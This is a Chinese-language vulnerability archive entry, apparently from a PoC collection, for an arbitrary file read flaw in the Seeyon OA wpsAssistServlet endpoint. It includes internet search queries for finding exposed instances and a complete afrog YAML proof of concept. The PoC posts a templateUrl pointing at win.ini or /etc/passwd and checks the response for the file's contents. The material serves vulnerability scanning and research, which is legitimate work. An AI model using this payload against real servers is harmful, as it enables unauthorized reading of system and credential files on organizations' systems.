---
title: 'seeyon-wpsassistservlet-fileread: 致远OA wpsAssistServlet 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: 致远OA wpsAssistServlet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-wpsassistservlet-fileread.yaml
biupoc_url: https://poc.biu.life/ti/oDTb8EpK15sBNQA7PSr5gAQDtvMFQCYVBOnIshXI56xgk-EK2CK2UMa9kJhWG4ieHTHtWcfJtCb8-KnY3zX_IG1xCGht8jGAWjTNTjkfPdfNvk4GTE6w1iNQmK41uS_ZkT-fqd__sw
references:
- https://cn-sec.com/archives/2162635.html
- https://github.com/Yuan08o/pocs/blob/main/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20wpsAssistServlet%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/gobysec/GobyVuls/blob/master/RSeeyou-OA_wpsAssistServlet_templateUrl_Arbitrary_File_Read_Vulnerability.md
- https://www.ddpoc.com/DVB-2023-4966.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-wpsAssistServlet-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
---

# seeyon-wpsassistservlet-fileread: 致远OA wpsAssistServlet 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oDTb8EpK15sBNQA7PSr5gAQDtvMFQCYVBOnIshXI56xgk-EK2CK2UMa9kJhWG4ieHTHtWcfJtCb8-KnY3zX_IG1xCGht8jGAWjTNTjkfPdfNvk4GTE6w1iNQmK41uS_ZkT-fqd__sw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：致远OA wpsAssistServlet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友致远有A6和A8两大协同软件产品线：A6协同管理软件以其成熟稳定、“易用、好用、适用”的产品特性被业界誉为“协同经典”。2007年底发布的A8协同管理软件，以强力支持集团化、多语言和跨平台应用为特点，被业界誉为“中国协同应用软件的新标准”。致远互联-OA wpsAssistServlet接口存在任意文件读取漏洞容易造成敏感信息泄露。FOFA: app="致远互联-OA" && title="V8.0SP2"ZoomEye: app:"用友 致远OA"

## PoC

```yaml
id: seeyon-wpsassistservlet-fileread

info:
  name: 致远OA wpsAssistServlet 任意文件读取漏洞
  author: fgz
  severity: high
  verified: true
  description: |-
    用友致远有A6和A8两大协同软件产品线：A6协同管理软件以其成熟稳定、“易用、好用、适用”的产品特性被业界誉为“协同经典”。2007年底发布的A8协同管理软件，以强力支持集团化、多语言和跨平台应用为特点，被业界誉为“中国协同应用软件的新标准”。致远互联-OA wpsAssistServlet接口存在任意文件读取漏洞容易造成敏感信息泄露。
    FOFA: app="致远互联-OA" && title="V8.0SP2"
    ZoomEye: app:"用友 致远OA"
  reference:
    - https://mp.weixin.qq.com/s/-bm9pSEb9CNADXtI6WjPIg
  tags: seeyon,fileread
  created: 2023/11/02

rules:
  r0:
    request:
      method: POST
      path: /seeyon/wpsAssistServlet
      body: flag=template&templateUrl=c:/windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b"bit app support") && response.body.bcontains(b"fonts") && response.body.bcontains(b"extensions")
  r1:
    request:
      method: POST
      path: /seeyon/wpsAssistServlet
      body: flag=template&templateUrl=/etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_seeyon-wpsassistservlet-fileread-致远oa-wpsassistservlet-任意文件读取漏洞.yaml`](../../pocs/2025/2025_seeyon-wpsassistservlet-fileread-致远oa-wpsassistservlet-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-wpsassistservlet-fileread.yaml
- https://cn-sec.com/archives/2162635.html
- https://github.com/Yuan08o/pocs/blob/main/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20wpsAssistServlet%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/gobysec/GobyVuls/blob/master/RSeeyou-OA_wpsAssistServlet_templateUrl_Arbitrary_File_Read_Vulnerability.md
- https://www.ddpoc.com/DVB-2023-4966.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-wpsAssistServlet-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
